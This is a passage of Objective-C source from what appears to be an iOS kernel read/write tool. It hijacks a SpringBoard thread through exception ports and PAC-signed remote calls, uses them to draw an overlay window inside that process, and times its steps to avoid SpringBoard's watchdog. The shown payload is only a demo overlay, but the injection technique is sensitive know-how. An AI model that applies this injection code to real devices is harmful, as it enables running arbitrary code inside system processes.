            RCDuoOverlayPhasePauseSeconds, difftimeFn, runLoopFn,
            runLoopMode, logger, error, @"phase-1")) return NO;
    if (progress) progress(2);

    uint64_t pathString = 0, image = 0;
    if (!RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend, stringClass,
            "stringWithUTF8String:", 1, buffer, 0, 0, 0, &pathString,
            logger, error)) return NO;
    if (pathString && !RCDuoRemoteMessage(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, objcMsgSend, imageClass,
            "imageWithContentsOfFile:", 1, pathString, 0, 0, 0, &image,
            logger, error)) return NO;
    if (!image) {
        uint64_t star = 0, configuration = 0;
        if (!RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
                exceptionPort, pending, pendingActive, objcMsgSend,
                stringClass, "stringWithUTF8String:", 1,
                buffer + offsetStar, 0, 0, 0, &star, logger, error)) return NO;
        if (configurationClass) {
            arguments[0] = 100;
            arguments[1] = 0;
            if (!RCDuoRemoteDispatch(signer, targetThread,
                    targetOriginalOptions, exceptionPort, pending,
                    pendingActive, difftimeFn, arguments, 2, NULL, 0, NULL,
                    logger, error, @"symbol-size") ||
                !RCDuoRemoteMessage(signer, targetThread,
                    targetOriginalOptions, exceptionPort, pending,
                    pendingActive, objcMsgSend, configurationClass,
                    "configurationWithPointSize:", 0, 0, 0, 0, 0,
                    &configuration, logger, error)) return NO;
        }
        if (!RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
                exceptionPort, pending, pendingActive, objcMsgSend,
                imageClass, configuration ?
                    "systemImageNamed:withConfiguration:" :
                    "systemImageNamed:", configuration ? 2 : 1,
                star, configuration, 0, 0, &image, logger, error)) return NO;
    }
    if (!image) return NO;
    uint64_t cgImage = 0;
    if (!RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend, image,
            "CGImage", 0, 0, 0, 0, 0, &cgImage, logger, error)) return NO;
    if (cgImage) {
        arguments[0] = 2;
        arguments[1] = 0;
        if (!RCDuoRemoteDispatch(signer, targetThread, targetOriginalOptions,
                exceptionPort, pending, pendingActive, difftimeFn, arguments,
                2, NULL, 0, NULL, logger, error, @"image-scale")) return NO;
        uint64_t scaled = 0;
        if (!RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
                exceptionPort, pending, pendingActive, objcMsgSend,
                imageClass, "imageWithCGImage:scale:orientation:", 2,
                cgImage, 0, 0, 0, &scaled, logger, error)) return NO;
        if (scaled) image = scaled;
    }
    uint64_t imageView = 0, layer = 0;
    if (!RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend,
            imageViewClass, "alloc", 0, 0, 0, 0, 0, &imageView, logger,
            error) ||
        !RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend, imageView,
            "initWithImage:", 1, image, 0, 0, 0, &imageView, logger,
            error) || !imageView ||
        !RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend, window,
            "addSubview:", 1, imageView, 0, 0, 0, NULL, logger, error) ||
        !RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend, imageView,
            "layer", 0, 0, 0, 0, 0, &layer, logger, error)) return NO;

    uint64_t keyX = 0, keyY = 0, animationX = 0;
    uint64_t number50 = 0, number325 = 0;
    if (!RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend, stringClass,
            "stringWithUTF8String:", 1, buffer + offsetKeyX, 0, 0, 0,
            &keyX, logger, error) ||
        !RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend, stringClass,
            "stringWithUTF8String:", 1, buffer + offsetKeyY, 0, 0, 0,
            &keyY, logger, error) ||
        !RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend,
            animationClass, "animationWithKeyPath:", 1, keyX, 0, 0, 0,
            &animationX, logger, error) ||
        !RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend, numberClass,
            "numberWithInt:", 1, 50, 0, 0, 0, &number50, logger, error))
        return NO;
    if (animationX && number50 && !RCDuoRemoteMessage(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, objcMsgSend, animationX,
            "setFromValue:", 1, number50, 0, 0, 0, NULL, logger, error))
        return NO;
    if (!RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend, numberClass,
            "numberWithInt:", 1, 325, 0, 0, 0, &number325, logger, error))
        return NO;

    if (!RCDuoRemotePhasePause(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive,
            RCDuoOverlayPhasePauseSeconds, difftimeFn, runLoopFn,
            runLoopMode, logger, error, @"phase-2")) return NO;
    if (progress) progress(3);

    if (animationX && number325 && !RCDuoRemoteMessage(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, objcMsgSend, animationX, "setToValue:",
            1, number325, 0, 0, 0, NULL, logger, error)) return NO;
    arguments[0] = buffer + offsetDurationX;
    if (!RCDuoRemoteDispatch(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, atofFn, arguments, 1,
            NULL, 0, NULL, logger, error, @"duration-x") ||
        (animationX && !RCDuoRemoteMessage(signer, targetThread,
            targetOriginalOptions, exceptionPort, pending, pendingActive,
            objcMsgSend, animationX, "setDuration:", 0, 0, 0, 0, 0, NULL,
            logger, error))) return NO;
    arguments[0] = 1000000000;
    arguments[1] = 0;
    if (!RCDuoRemoteDispatch(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, difftimeFn, arguments, 2,
            NULL, 0, NULL, logger, error, @"repeat-duration-x") ||
        (animationX && !RCDuoRemoteMessage(signer, targetThread,
            targetOriginalOptions, exceptionPort, pending, pendingActive,
            objcMsgSend, animationX, "setRepeatDuration:", 0, 0, 0, 0, 0,
            NULL, logger, error)) ||
        (animationX && !RCDuoRemoteMessage(signer, targetThread,
            targetOriginalOptions, exceptionPort, pending, pendingActive,
            objcMsgSend, animationX, "setAutoreverses:", 1, 1, 0, 0, 0,
            NULL, logger, error))) return NO;

    uint64_t timing = 0;
    if (timingClass && linearName && !RCDuoRemoteMessage(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, objcMsgSend, timingClass,
            "functionWithName:", 1, linearName, 0, 0, 0, &timing, logger,
            error)) return NO;
    if (animationX && timing && !RCDuoRemoteMessage(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, objcMsgSend, animationX,
            "setTimingFunction:", 1, timing, 0, 0, 0, NULL, logger,
            error)) return NO;

    /* The remaining phase performs enough exception round trips to exceed
     * SpringBoard's watchdog window on a busy device. Service its main run
     * loop once here while the overlay is still hidden. */
    if (!RCDuoRemotePhasePause(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, 1, difftimeFn, runLoopFn,
            runLoopMode, logger, error, @"phase-3-checkin")) return NO;

    uint64_t keyBX = 0, keyBY = 0, animationY = 0, number617 = 0;
    if (!RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend, stringClass,
            "stringWithUTF8String:", 1, buffer + offsetKeyBX, 0, 0, 0,
            &keyBX, logger, error) ||
        !RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend,
            animationClass, "animationWithKeyPath:", 1, keyY, 0, 0, 0,
            &animationY, logger, error)) return NO;
    if (animationY && number50 && !RCDuoRemoteMessage(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, objcMsgSend, animationY,
            "setFromValue:", 1, number50, 0, 0, 0, NULL, logger, error))
        return NO;
    if (!RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend, numberClass,
            "numberWithInt:", 1, 617, 0, 0, 0, &number617, logger, error))
        return NO;
    if (animationY && number617 && !RCDuoRemoteMessage(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, objcMsgSend, animationY, "setToValue:",
            1, number617, 0, 0, 0, NULL, logger, error)) return NO;
    arguments[0] = buffer + offsetDurationY;
    if (!RCDuoRemoteDispatch(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, atofFn, arguments, 1,
            NULL, 0, NULL, logger, error, @"duration-y") ||
        (animationY && !RCDuoRemoteMessage(signer, targetThread,
            targetOriginalOptions, exceptionPort, pending, pendingActive,
            objcMsgSend, animationY, "setDuration:", 0, 0, 0, 0, 0, NULL,
            logger, error))) return NO;
    arguments[0] = 1000000000;
    arguments[1] = 0;
    if (!RCDuoRemoteDispatch(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, difftimeFn, arguments, 2,
            NULL, 0, NULL, logger, error, @"repeat-duration-y") ||
        (animationY && !RCDuoRemoteMessage(signer, targetThread,
            targetOriginalOptions, exceptionPort, pending, pendingActive,
            objcMsgSend, animationY, "setRepeatDuration:", 0, 0, 0, 0, 0,
            NULL, logger, error)) ||
        (animationY && !RCDuoRemoteMessage(signer, targetThread,
            targetOriginalOptions, exceptionPort, pending, pendingActive,
            objcMsgSend, animationY, "setAutoreverses:", 1, 1, 0, 0, 0,
            NULL, logger, error))) return NO;
    if (animationY && timing && !RCDuoRemoteMessage(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, objcMsgSend, animationY,
            "setTimingFunction:", 1, timing, 0, 0, 0, NULL, logger,
            error)) return NO;
    if (!RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend, stringClass,
            "stringWithUTF8String:", 1, buffer + offsetKeyBY, 0, 0, 0,
            &keyBY, logger, error)) return NO;
    if (layer && animationX && keyBX && !RCDuoRemoteMessage(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, objcMsgSend, layer,
            "addAnimation:forKey:", 2, animationX, keyBX, 0, 0, NULL,
            logger, error)) return NO;
    if (layer && animationY && keyBY && !RCDuoRemoteMessage(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, objcMsgSend, layer,
            "addAnimation:forKey:", 2, animationY, keyBY, 0, 0, NULL,
            logger, error)) return NO;
    if (!RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend, window,
            "setHidden:", 1, 0, 0, 0, 0, NULL, logger, error)) return NO;
    /* Do not enter another nested SpringBoard run loop after unhiding the
     * window.  Restore the captured outer main-loop state immediately; that
     * loop performs the normal CoreAnimation commit without keeping the
     * watchdog dependency on this app alive. */
    RCLog(logger,
        @"RC DUO CALL overlay=PASS window=0x%016llx image_view=0x%016llx restore=outer-run-loop",
        window, imageView);
    return YES;
}

typedef NS_ENUM(NSInteger, RCDuoRemoteOperation) {
    RCDuoRemoteOperationGetPID = 0,
    RCDuoRemoteOperationOverlayDemo = 1,
    RCDuoRemoteOperationOverlayOn = 2,
    RCDuoRemoteOperationOverlayOff = 3,
    RCDuoRemoteOperationHUDApply = 4,
    RCDuoRemoteOperationGeneral = 5,
};

static BOOL RCRunDuoRemoteCall(RCDuoRemoteOperation operation,
                               void (^progress)(NSInteger),
                               pid_t *remotePID, krw_log_block_t logger,
                               NSError **error);
static BOOL RCDuoGeneralSessionLoop(
    RCDuoPACSigner *signer, uint64_t targetThread,
    uint64_t targetOriginalOptions, mach_port_t exceptionPort,
    RCDuoExceptionMessage *pending, BOOL *pendingActive,
    pid_t targetPID, krw_log_block_t logger, NSError **error);

/*
 * KRW Engine SpringBoard overlay.
 *
 * On the validated iPhone 18,3 / 27.2.1 setup, touch-through over another
 * app requires AXUIPassiveWindow as the full-screen window (looked up inside
 * SpringBoard with objc_getClass). Window level is set through KVC +
 * NSNumber; a small interactive UIWindow at the top-left (frame through KVC +
 * NSValue bytes) carries an EXIT button whose action is
 * [UIApplication sharedApplication] terminateWithSuccess.
 *
 * Geometry of the passive window's subviews uses Auto Layout anchors because
 * RemoteCall can only pass integer GPR arguments plus one double in d0 (seeded
 * by atof() immediately before the consuming objc_msgSend). The windows are
 * tagged with accessibility identifiers so a later launch can find, hide, or
 * re-show them.
 */
enum {
    RCDuoHUDPhasePauseSeconds = 6,
    RCDuoHUDCheckinPauseSeconds = 1,
};

typedef struct {
    RCDuoPACSigner *signer;
    uint64_t targetThread;
    uint64_t targetOriginalOptions;
    mach_port_t exceptionPort;
    RCDuoExceptionMessage *pending;
    BOOL *pendingActive;
    uint64_t objcMsgSend;
    uint64_t atofFn;
    uint64_t buffer;
} RCDuoHUDCallContext;

static BOOL RCDuoHUDSend(krw_log_block_t logger, NSError **error,
                         RCDuoHUDCallContext *context, uint64_t function,
                         const uint64_t *arguments, NSUInteger count,
                         uint64_t *result, NSString *label) {
    return RCDuoRemoteDispatch(
        context->signer, context->targetThread, context->targetOriginalOptions,
        context->exceptionPort, context->pending, context->pendingActive,
        function, arguments, count, NULL, 0, result, logger, error, label);
}

static BOOL RCDuoHUDMessage(krw_log_block_t logger, NSError **error,
                            RCDuoHUDCallContext *context, uint64_t receiver,
                            const char *selector, NSUInteger argumentCount,
                            uint64_t a1, uint64_t a2, uint64_t a3,
                            uint64_t a4, uint64_t *result) {
    return RCDuoRemoteMessage(
        context->signer, context->targetThread, context->targetOriginalOptions,
        context->exceptionPort, context->pending, context->pendingActive,
        context->objcMsgSend, receiver, selector, argumentCount, a1, a2, a3,
        a4, result, logger, error);
}

static BOOL RCDuoHUDString(krw_log_block_t logger, NSError **error,
                           RCDuoHUDCallContext *context,
                           uint64_t stringClass, uint64_t offset,
                           uint64_t *stringOut) {
    return RCDuoHUDMessage(logger, error, context, stringClass,
                           "stringWithUTF8String:", 1,
                           context->buffer + offset, 0, 0, 0, stringOut);
}

// atof() returns the parsed value in d0. The next dispatch leaves the FP
// register bank untouched while replacing only GPRs and PC, so the following
// objc_msgSend receives the value as its single CGFloat/double argument.
static BOOL RCDuoHUDPreloadDouble(krw_log_block_t logger, NSError **error,
                                  RCDuoHUDCallContext *context,
                                  uint64_t offset) {
    uint64_t arguments[1] = {context->buffer + offset};
    return RCDuoHUDSend(logger, error, context, context->atofFn, arguments, 1,
                        NULL, @"atof");
}

static BOOL RCDuoHUDConstrain(krw_log_block_t logger, NSError **error,
                              RCDuoHUDCallContext *context, uint64_t view,
                              const char *anchorSelector,
                              uint64_t targetAnchor,
                              uint64_t constraintOwner) {
    uint64_t anchor = 0, constraint = 0;
    if (!RCDuoHUDMessage(logger, error, context, view, anchorSelector, 0, 0,
                         0, 0, 0, &anchor) || !anchor) {
        return NO;
    }
    if (!RCDuoHUDMessage(logger, error, context, anchor,
                         "constraintEqualToAnchor:", 1, targetAnchor, 0, 0, 0,
                         &constraint) || !constraint) {
        return NO;
    }
    return RCDuoHUDMessage(logger, error, context, constraintOwner,
                           "addConstraint:", 1, constraint, 0, 0, 0, NULL);
}

static BOOL RCDuoHUDScanWindows(krw_log_block_t logger, NSError **error,
                                RCDuoHUDCallContext *context,
                                uint64_t appClass, uint64_t stringClass,
                                uint64_t identifierOffset, BOOL *found,
                                uint64_t *foundWindow, uint64_t *scanned) {
    *found = NO;
    *foundWindow = 0;
    *scanned = 0;
    uint64_t identifier = 0;
    if (!RCDuoHUDString(logger, error, context, stringClass, identifierOffset,
                        &identifier) || !identifier) {
        return NO;
    }
    uint64_t app = 0, windows = 0, count = 0;
    if (!RCDuoHUDMessage(logger, error, context, appClass,
                         "sharedApplication", 0, 0, 0, 0, 0, &app) || !app ||
        !RCDuoHUDMessage(logger, error, context, app, "windows", 0, 0, 0, 0,
                         0, &windows) || !windows ||
        !RCDuoHUDMessage(logger, error, context, windows, "count", 0, 0, 0, 0,
                         0, &count)) {
        return NO;
    }
    if (count > 64) count = 64;
    for (uint64_t index = 0; index < count; ++index) {
        uint64_t window = 0, windowIdentifier = 0, equal = 0;
        if (!RCDuoHUDMessage(logger, error, context, windows,
                             "objectAtIndex:", 1, index, 0, 0, 0,
                             &window)) {
            return NO;
        }
        if (!window) continue;
        if (!RCDuoHUDMessage(logger, error, context, window,
                             "accessibilityIdentifier", 0, 0, 0, 0, 0,
                             &windowIdentifier)) {
            return NO;
        }
        if (!windowIdentifier) continue;
        if (!RCDuoHUDMessage(logger, error, context, windowIdentifier,
                             "isEqualToString:", 1, identifier, 0, 0, 0,
                             &equal)) {
            return NO;
        }
        if (equal) {
            *found = YES;
            *foundWindow = window;
            *scanned = index + 1;
            return YES;
        }
    }
    *scanned = count;
    return YES;
}

// Looks up a class inside SpringBoard itself (needed for private UIKit
// classes such as AXUIPassiveWindow that are not loaded in this app).
static BOOL RCDuoHUDLookupClass(krw_log_block_t logger, NSError **error,
                                RCDuoHUDCallContext *context,
                                uint64_t objcGetClassFn,
                                uint64_t classNameOffset,
                                uint64_t *classOut) {
    uint64_t arguments[1] = {context->buffer + classNameOffset};
    uint64_t result = 0;
    if (!RCDuoHUDSend(logger, error, context, objcGetClassFn, arguments, 1,
                      &result, @"objc_getClass")) {
        return NO;
    }
    *classOut = result;
    return YES;
}

static BOOL RCDuoRunHUDOverlay(
    RCDuoPACSigner *signer, uint64_t targetThread,
    uint64_t targetOriginalOptions, mach_port_t exceptionPort,
    RCDuoExceptionMessage *pending, BOOL *pendingActive, BOOL enable,
    void (^progress)(NSInteger), krw_log_block_t logger, NSError **error) {
    uint64_t objcMsgSend = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT,
                                                         "objc_msgSend");
    uint64_t objcGetClassFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT,
                                                           "objc_getClass");
    uint64_t mallocFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "malloc");
    uint64_t memsetFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "memset");
    uint64_t setjmpFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "setjmp");
    if (!setjmpFn)
        setjmpFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "_setjmp");
    uint64_t difftimeFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT,
                                                         "difftime");
    uint64_t atofFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "atof");
    uint64_t runLoopFn = (uint64_t)(uintptr_t)dlsym(
        RTLD_DEFAULT, "CFRunLoopRunInMode");
    void *runLoopModeSymbol = dlsym(
        RTLD_DEFAULT, "kCFRunLoopDefaultMode");
    uint64_t runLoopMode = runLoopModeSymbol ?
        *(uint64_t *)runLoopModeSymbol : 0;
    if (!objcMsgSend || !objcGetClassFn || !mallocFn || !memsetFn ||
        !setjmpFn || !difftimeFn || !atofFn || !runLoopFn || !runLoopMode) {
        if (error) *error = RCError(164,
            @"overlay shared-cache call targets were unavailable");
        return NO;
    }
    if (!RCDuoTranslateSharedCacheAddress(
            signer, runLoopMode, NO, &runLoopMode, error,
            @"kCFRunLoopDefaultMode")) return NO;

    uint64_t appClass = RCDuoClass(signer, "UIApplication");
    uint64_t windowClass = RCDuoClass(signer, "UIWindow");
    uint64_t viewClass = RCDuoClass(signer, "UIView");
    uint64_t labelClass = RCDuoClass(signer, "UILabel");
    uint64_t buttonClass = RCDuoClass(signer, "UIButton");
    uint64_t colorClass = RCDuoClass(signer, "UIColor");
    uint64_t fontClass = RCDuoClass(signer, "UIFont");
    uint64_t stringClass = RCDuoClass(signer, "NSString");
    uint64_t numberClass = RCDuoClass(signer, "NSNumber");
    uint64_t valueClass = RCDuoClass(signer, "NSValue");
    if (!appClass || !windowClass || !viewClass || !labelClass ||
        !buttonClass || !colorClass || !fontClass || !stringClass ||
        !numberClass || !valueClass) {
        if (error) *error = RCError(165,
            @"overlay UIKit class resolution failed");
        return NO;
    }

    uint8_t table[0x600] = {0};
    size_t length = 0;
#define RC_HUD_APPEND_TEXT(variable, text) \
    size_t variable = length; \
    memcpy(table + length, text, sizeof(text)); \
    length += sizeof(text)
    RC_HUD_APPEND_TEXT(offsetCenterText, "KRW Engine");
    RC_HUD_APPEND_TEXT(offsetBottomText, "KRW Engine v0.1 - overlay ON");
    RC_HUD_APPEND_TEXT(offsetIdentifier, "KRWEngineOverlay");
    RC_HUD_APPEND_TEXT(offsetExitIdentifier, "KRWEngineExit");
    RC_HUD_APPEND_TEXT(offsetPassiveClass, "AXUIPassiveWindow");
    RC_HUD_APPEND_TEXT(offsetWindowLevelKey, "windowLevel");
    RC_HUD_APPEND_TEXT(offsetFrameKey, "frame");
    RC_HUD_APPEND_TEXT(offsetCGRectType, "{CGRect={CGPoint=dd}{CGSize=dd}}");
    RC_HUD_APPEND_TEXT(offsetExitTitle, "EXIT");
    RC_HUD_APPEND_TEXT(offsetTintAlpha, "0.28");
    RC_HUD_APPEND_TEXT(offsetBarAlpha, "0.55");
    RC_HUD_APPEND_TEXT(offsetBarHeight, "64");
    RC_HUD_APPEND_TEXT(offsetCenterFont, "30");
    RC_HUD_APPEND_TEXT(offsetBottomFont, "14");
#undef RC_HUD_APPEND_TEXT
    length = (length + 7) & ~(size_t)7;
    size_t offsetCGRect = length;
    double exitRect[4] = {0.0, 0.0, 80.0, 80.0};
    memcpy(table + length, exitRect, sizeof(exitRect));
    length += sizeof(exitRect);
    if (length > sizeof(table)) {
        if (error) *error = RCError(166, @"overlay string table overflow");
        return NO;
    }

    RCDuoHUDCallContext context = {
        .signer = signer,
        .targetThread = targetThread,
        .targetOriginalOptions = targetOriginalOptions,
        .exceptionPort = exceptionPort,
        .pending = pending,
        .pendingActive = pendingActive,
        .objcMsgSend = objcMsgSend,
        .atofFn = atofFn,
        .buffer = 0,
    };

    uint64_t arguments[8] = {0};
    uint64_t result = 0;
    if (progress) progress(1);
    arguments[0] = 0x600;
    if (!RCDuoHUDSend(logger, error, &context, mallocFn, arguments, 1,
                      &result, @"overlay-malloc")) return NO;
    uint64_t buffer = result;
    if (!buffer) {
        if (error && !*error) *error = RCError(166,
            @"overlay scratch buffer allocation failed");
        return NO;
    }
    arguments[0] = buffer;
    arguments[1] = 0;
    arguments[2] = 0x600;
    if (!RCDuoHUDSend(logger, error, &context, memsetFn, arguments, 3, NULL,
                      @"overlay-memset")) return NO;
    context.buffer = buffer;
    NSUInteger spills = (length + RCDuoOverlaySpillBytes - 1) /
        RCDuoOverlaySpillBytes;
    for (NSUInteger spill = 0; spill < spills; ++spill) {
        uint64_t data[10] = {0};
        size_t amount = length - spill * RCDuoOverlaySpillBytes;
        if (amount > RCDuoOverlaySpillBytes)
            amount = RCDuoOverlaySpillBytes;
        memcpy(data, table + spill * RCDuoOverlaySpillBytes, amount);
        arguments[0] = buffer + spill * RCDuoOverlaySpillBytes;
        if (!RCDuoRemoteDispatch(signer, targetThread, targetOriginalOptions,
                exceptionPort, pending, pendingActive, setjmpFn, arguments, 1,
                data, 10, NULL, logger, error, @"overlay-spill")) return NO;
    }

    // Reuse existing tagged windows across launches so ON/OFF stay idempotent.
    BOOL foundOverlay = NO, foundExit = NO;
    uint64_t overlayWindow = 0, exitWindow = 0, scanned = 0;
    if (!RCDuoHUDScanWindows(logger, error, &context, appClass, stringClass,
                             offsetIdentifier, &foundOverlay, &overlayWindow,
                             &scanned)) return NO;
    if (!RCDuoHUDScanWindows(logger, error, &context, appClass, stringClass,
                             offsetExitIdentifier, &foundExit, &exitWindow,
                             &scanned)) return NO;
    if (!enable) {
        if (foundOverlay &&
            !RCDuoHUDMessage(logger, error, &context, overlayWindow,
                             "setHidden:", 1, 1, 0, 0, 0, NULL)) return NO;
        if (foundExit &&
            !RCDuoHUDMessage(logger, error, &context, exitWindow,
                             "setHidden:", 1, 1, 0, 0, 0, NULL)) return NO;
        if (progress) progress(3);
        RCLog(logger,
            @"RC DUO OVERLAY overlay=OFF overlayFound=%d exitFound=%d",
            foundOverlay, foundExit);
        return YES;
    }

    uint64_t app = 0, windows = 0, host = 0, scene = 0;
    uint64_t white = 0, red = 0, keyWindowLevel = 0, keyFrame = 0;
    uint64_t frameValue = 0;
    if (!foundOverlay || !foundExit) {
        if (!RCDuoHUDMessage(logger, error, &context, appClass,
                             "sharedApplication", 0, 0, 0, 0, 0, &app) ||
            !app ||
            !RCDuoHUDMessage(logger, error, &context, app, "windows", 0, 0, 0,
                             0, 0, &windows) || !windows ||
            !RCDuoHUDMessage(logger, error, &context, windows, "firstObject",
                             0, 0, 0, 0, 0, &host) || !host ||
            !RCDuoHUDMessage(logger, error, &context, host, "windowScene", 0,
                             0, 0, 0, 0, &scene) || !scene ||
            !RCDuoHUDMessage(logger, error, &context, colorClass, "whiteColor",
                             0, 0, 0, 0, 0, &white) || !white ||
            !RCDuoHUDMessage(logger, error, &context, colorClass, "redColor",
                             0, 0, 0, 0, 0, &red) || !red ||
            !RCDuoHUDString(logger, error, &context, stringClass,
                            offsetWindowLevelKey, &keyWindowLevel) ||
            !keyWindowLevel ||
            !RCDuoHUDString(logger, error, &context, stringClass,
                            offsetFrameKey, &keyFrame) || !keyFrame ||
            !RCDuoHUDMessage(logger, error, &context, valueClass,
                             "valueWithBytes:objCType:", 2,
                             buffer + offsetCGRect,
                             buffer + offsetCGRectType, 0, 0,
                             &frameValue) || !frameValue) {
            if (error && !*error) *error = RCError(166,
                @"overlay scene or KVC constants unavailable");
            return NO;
        }
    }

    BOOL created = NO;

    if (!foundOverlay) {
        created = YES;
        uint64_t passiveWindowClass = 0;
        if (!RCDuoHUDLookupClass(logger, error, &context, objcGetClassFn,
                                 offsetPassiveClass, &passiveWindowClass) ||
            !passiveWindowClass) {
            if (error && !*error) *error = RCError(166,
                @"AXUIPassiveWindow is unavailable in SpringBoard");
            return NO;
        }

        // ---- phase 1: passive window, tint, tint constraints ----
        uint64_t window = 0, levelNumber = 0;
        if (!RCDuoHUDMessage(logger, error, &context, passiveWindowClass,
                             "alloc", 0, 0, 0, 0, 0, &window) ||
            !window ||
            !RCDuoHUDMessage(logger, error, &context, window,
                             "initWithWindowScene:", 1, scene, 0, 0, 0,
                             &window) || !window ||
            !RCDuoHUDMessage(logger, error, &context, numberClass,
                             "numberWithInt:", 1, 1000000, 0, 0, 0,
                             &levelNumber) || !levelNumber ||
            !RCDuoHUDMessage(logger, error, &context, window,
                             "setValue:forKey:", 2, levelNumber,
                             keyWindowLevel, 0, 0, NULL) ||
            !RCDuoHUDMessage(logger, error, &context, window, "setHidden:", 1,
                             1, 0, 0, 0, NULL)) {
            if (error && !*error) *error = RCError(166,
                @"AXUIPassiveWindow creation failed");
            return NO;
        }
        uint64_t identifier = 0;
        if (!RCDuoHUDString(logger, error, &context, stringClass,
                            offsetIdentifier, &identifier) || !identifier ||
            !RCDuoHUDMessage(logger, error, &context, window,
                             "setAccessibilityIdentifier:", 1, identifier, 0,
                             0, 0, NULL)) return NO;

        uint64_t winLeading = 0, winTrailing = 0, winTop = 0, winBottom = 0;
        uint64_t winCenterX = 0, winCenterY = 0;
        if (!RCDuoHUDMessage(logger, error, &context, window, "leadingAnchor",
                             0, 0, 0, 0, 0, &winLeading) || !winLeading ||
            !RCDuoHUDMessage(logger, error, &context, window, "trailingAnchor",
                             0, 0, 0, 0, 0, &winTrailing) || !winTrailing ||
            !RCDuoHUDMessage(logger, error, &context, window, "topAnchor", 0,
                             0, 0, 0, 0, &winTop) || !winTop ||
            !RCDuoHUDMessage(logger, error, &context, window, "bottomAnchor",
                             0, 0, 0, 0, 0, &winBottom) || !winBottom ||
            !RCDuoHUDMessage(logger, error, &context, window, "centerXAnchor",
                             0, 0, 0, 0, 0, &winCenterX) || !winCenterX ||
            !RCDuoHUDMessage(logger, error, &context, window, "centerYAnchor",
                             0, 0, 0, 0, 0, &winCenterY) || !winCenterY)
            return NO;

        uint64_t tint = 0;
        if (!RCDuoHUDMessage(logger, error, &context, viewClass, "alloc", 0, 0,
                             0, 0, 0, &tint) ||
            !RCDuoHUDMessage(logger, error, &context, tint, "init", 0, 0, 0,
                             0, 0, &tint) || !tint ||
            !RCDuoHUDMessage(logger, error, &context, tint,
                             "setBackgroundColor:", 1, red, 0, 0, 0, NULL) ||
            !RCDuoHUDPreloadDouble(logger, error, &context,
                                   offsetTintAlpha) ||
            !RCDuoHUDMessage(logger, error, &context, tint, "setAlpha:", 0, 0,
                             0, 0, 0, NULL) ||
            !RCDuoHUDMessage(logger, error, &context, tint,
                             "setTranslatesAutoresizingMaskIntoConstraints:",
                             1, 0, 0, 0, 0, NULL) ||
            !RCDuoHUDMessage(logger, error, &context, window, "addSubview:", 1,
                             tint, 0, 0, 0, NULL) ||
            !RCDuoHUDConstrain(logger, error, &context, tint, "leadingAnchor",
                               winLeading, window) ||
            !RCDuoHUDConstrain(logger, error, &context, tint,
                               "trailingAnchor", winTrailing, window) ||
            !RCDuoHUDConstrain(logger, error, &context, tint, "topAnchor",
                               winTop, window) ||
            !RCDuoHUDConstrain(logger, error, &context, tint, "bottomAnchor",
                               winBottom, window)) return NO;

        if (!RCDuoRemotePhasePause(signer, targetThread, targetOriginalOptions,
                exceptionPort, pending, pendingActive,
                RCDuoHUDPhasePauseSeconds, difftimeFn, runLoopFn, runLoopMode,
                logger, error, @"overlay-phase-1")) return NO;
        if (progress) progress(2);

        // ---- phase 2: center label, bottom bar, bar constraints ----
        uint64_t centerText = 0, centerLabel = 0, centerFont = 0;
        if (!RCDuoHUDString(logger, error, &context, stringClass,
